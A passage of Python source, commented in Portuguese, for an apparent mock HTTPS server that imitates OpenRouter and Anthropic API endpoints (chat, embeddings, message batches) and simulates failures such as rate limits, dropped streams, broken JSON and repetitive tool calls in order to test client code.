        if s.command=='GET' and host=='openrouter.ai' and s.path=='/api/v1/key':return s.out(200,dict(data=dict(label='x')))
        if case=='midia':
            if s.command=='GET' and s.path==lista:return s.out(200,LISTA_MIDIA[host])
            try:
                if midia(s,host,body,mine):return
            except (ValueError,KeyError,TypeError,IndexError,StopIteration) as e:mine['recusa']=repr(e);return s.out(400,dict(error=dict(message='x',type='invalid_request_error')))
            except OSError:mine['cortado']=True;s.close_connection=True;return
        if s.command=='GET' and s.path==lista:return s.out(200,LISTA[host])
        if s.command=='POST' and s.path==VETORES.get(host):
            # Busca por significado: só modelo e textos, até 64 por pedido. Os números vêm do mesmo ensaio do Simulador.
            try:b=json.loads(body);need(set(b)=={'model','input'} and isinstance(b['input'],list) and 0<len(b['input'])<=64 and all(isinstance(t,str) and t.strip() for t in b['input']),'campos')
            except (ValueError,KeyError,TypeError) as e:mine['recusa']=repr(e);return s.out(400,dict(error=dict(message='x',type='invalid_request_error')))
            V=ensaio.vetores(b['input'])['vetores'];n=sum(map(len,b['input']))//4;return s.out(200,dict(id='e1',object='list',model=b['model'],data=[dict(object='embedding',index=i,embedding=v) for i,v in reversed(list(enumerate(V)))],usage=dict(prompt_tokens=n,total_tokens=n)))
        if host=='api.anthropic.com' and s.path.startswith('/v1/messages/batches'):return s.lote(body,case,mine)
        # `folga`: o primeiro pedido de cada conversa bate no limite e pede seis segundos.
        if case=='folga' and s.command=='POST':
            FOLGA[h]=FOLGA.get(h,0)+1
            if FOLGA[h]==1:return s.out(*ERRO['limite'],Retry_After='6')
            case='roteiro'
        if s.command!='POST' or s.path!=conversa:return s.out(404,dict(error=dict(message='rota')))
        try:b=json.loads(body);I,M,T,C,X=D[family](b,host)
        except (ValueError,KeyError,TypeError,IndexError) as e:mine['recusa']=repr(e);return s.out(400,dict(error=dict(message='x',type='invalid_request_error')))
        n=sum(m['papel']=='modelo' for m in M)
        # `teimoso` pede sempre a mesma ferramenta, mesmo com o resultado dela na mão.
        r=ensaio.responde([m for m in M if m['papel']=='pessoa'] if case=='teimoso' else M,T,C,X,I)
        # Sem dúvida para fazer: a entrega dos agentes tem um campo só para a pergunta.
        if X and not r['pedidos'] and 'pergunta' in X.get('properties',{}):r['texto']=json.dumps(dict(json.loads(r['texto']),pergunta=''),ensure_ascii=False)
        if case=='teimoso':r['pedidos']=r['pedidos'][-1:]
        if case=='obediente':mine['obedeceu']=obedece(b,I,M,X,r,sum(m['papel']=='ferramenta' for m in M))
        if case=='roteiro':roteiro(I,M,X,r,n)
        if case=='kit':kit(I,M,T,X,r)
        if case=='json-ruim' and X and n<1 and not r['pedidos']:r['texto']='{"quebrado":'
        d=E[family](r,host)
        if not b.get('stream'):return s.out(200,d)
        s.send_response(200);s.send_header('Transfer-Encoding','chunked');s.send_header('Content-Type','text/event-stream');s.end_headers()
        try:
            for i,(name,v) in enumerate(S[family](d,b)):
                if case=='queda' and i==4:s.wfile.flush();s.connection.close();return
                raw=((f'event: {name}\n' if name else '')+'data: '+(v if isinstance(v,str) else json.dumps(v))+'\n\n').encode();s.wfile.write(b'%x\r\n'%len(raw)+raw+b'\r\n');s.wfile.flush();time.sleep(.4 if case=='devagar' else .04 if case=='calmo' else .002)
            s.wfile.write(b'0\r\n\r\n')
        except OSError:mine['cortado']=True;s.close_connection=True
    def lote(s,body,case,mine):
        """Lote de mensagens: criar, ver e ler o resultado, no formato da documentação da Anthropic. Termina na segunda consulta. LOTE-VENCE no pedido devolve vencido."""
        no=lambda e:(mine.update(recusa=repr(e)),s.out(400,dict(type='error',error=dict(type='invalid_request_error',message='x'))))[1]
        if s.command=='POST' and s.path=='/v1/messages/batches':
            try:
                b=json.loads(body);need(set(b)=={'requests'} and 0<len(b['requests'])<=100000,'campos')
                for q in b['requests']:need(set(q)=={'custom_id','params'} and re.fullmatch('[a-zA-Z0-9_-]{1,64}',q['custom_id']) and 'stream' not in q['params'],'pedido do lote');D['anthropic'](q['params'],'api.anthropic.com')
            except (ValueError,KeyError,TypeError,IndexError) as e:return no(e)
            i=f'msgbatch_{len(LOTES)+1}';LOTES[i]=dict(n=0,pedidos=b['requests']);return s.out(200,dict(id=i,type='message_batch',processing_status='in_progress',results_url=None))
        g=re.fullmatch(r'/v1/messages/batches/(msgbatch_\d+)(/results)?',s.path);v=g and LOTES.get(g[1])
        if not v or s.command!='GET':return s.out(404,dict(type='error',error=dict(type='not_found_error')))
        if not g[2]:v['n']+=1;return s.out(200,dict(id=g[1],type='message_batch',processing_status='ended' if v['n']>1 else 'in_progress',results_url='https://api.anthropic.com'+s.path+'/results' if v['n']>1 else None))
        if v['n']<2:return s.out(404,dict(type='error',error=dict(type='not_found_error')))
        linhas=[]
        for q in v['pedidos']:
            I,M,T,C,X=D['anthropic'](q['params'],'api.anthropic.com');r=ensaio.responde(M,T,C,X,I);roteiro(I,M,X,r,sum(m['papel']=='modelo' for m in M))
            linhas.append(json.dumps(dict(custom_id=q['custom_id'],result=dict(type='expired') if 'LOTE-VENCE' in json.dumps(q['params']) else dict(type='succeeded',message=E['anthropic'](r,'api.anthropic.com')))))
        raw='\n'.join(linhas).encode();s.send_response(200);s.send_header('Content-Type','application/x-jsonl');s.send_header('Content-Length',str(len(raw)));s.end_headers();s.wfile.write(raw)
    do_PUT=do_PATCH=do_DELETE=lambda s:s.go()
    do_GET=do_POST=go
if __name__=='__main__':
    if SISTEMAS and hasattr(SISTEMAS,'CASOS'):SISTEMAS.CASOS.update(CASOS)
    c=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER);c.load_cert_chain('/contrato/bom.pem','/contrato/bom.key');h=ThreadingHTTPServer(('0.0.0.0',443),H);h.daemon_threads=True;h.socket=c.wrap_socket(h.socket,server_side=True,do_handshake_on_connect=False);print('no ar',flush=True);h.serve_forever()
